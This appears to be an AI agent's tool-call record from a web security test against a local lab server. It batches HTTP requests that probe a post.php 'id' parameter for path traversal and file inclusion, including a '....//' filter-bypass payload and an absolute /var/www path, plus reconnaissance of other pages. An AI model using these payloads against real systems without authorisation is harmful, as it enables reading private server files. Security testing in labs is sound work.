# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"id_parent_index","params":{"max-body-size":300,"packet":"GET /post.php?id=../index.php HTTP/1.1\r\nHost: 127.0.0.1:32987\r\nConnection: close\r\n\r\n","timeout":15},"reason":"测试上级目录 ../ 是否被过滤","tool_name":"do_http_request"},{"identifier":"id_dotdotdot_slash_index","params":{"max-body-size":300,"packet":"GET /post.php?id=....//index.php HTTP/1.1\r\nHost: 127.0.0.1:32987\r\nConnection: close\r\n\r\n","timeout":15},"reason":"str_replace 型过滤绕过测试","tool_name":"do_http_request"},{"identifier":"id_abs_var www","params":{"max-body-size":300,"packet":"GET /post.php?id=/var/www/html/index.php HTTP/1.1\r\nHost: 127.0.0.1:32987\r\nConnection: close\r\n\r\n","timeout":15},"reason":"绝对路径确认 include 是否有目录前缀","tool_name":"do_http_request"},{"identifier":"about_file","params":{"max-body-size":800,"packet":"GET /about.php HTTP/1.1\r\nHost: 127.0.0.1:32987\r\nConnection: close\r\n\r\n","timeout":15},"reason":"收集 about.php 入口与参数","tool_name":"do_http_request"},{"identifier":"contact_file","params":{"max-body-size":800,"packet":"GET /contact.php HTTP/1.1\r\nHost: 127.0.0.1:32987\r\nConnection: close\r\n\r\n","timeout":15},"reason":"收集 contact.php 入口与参数","tool_name":"do_http_request"},{"identifier":"robots_txt","params":{"max-body-size":800,"packet":"GET /robots.txt HTTP/1.1\r\nHost: 127.0.0.1:32987\r\nConnection: close\r\n\r\n","timeout":15},"reason":"检查 robots.txt 路径线索","tool_name":"do_http_request"}],"identifier":"probe_prefix_and_pages"}
```

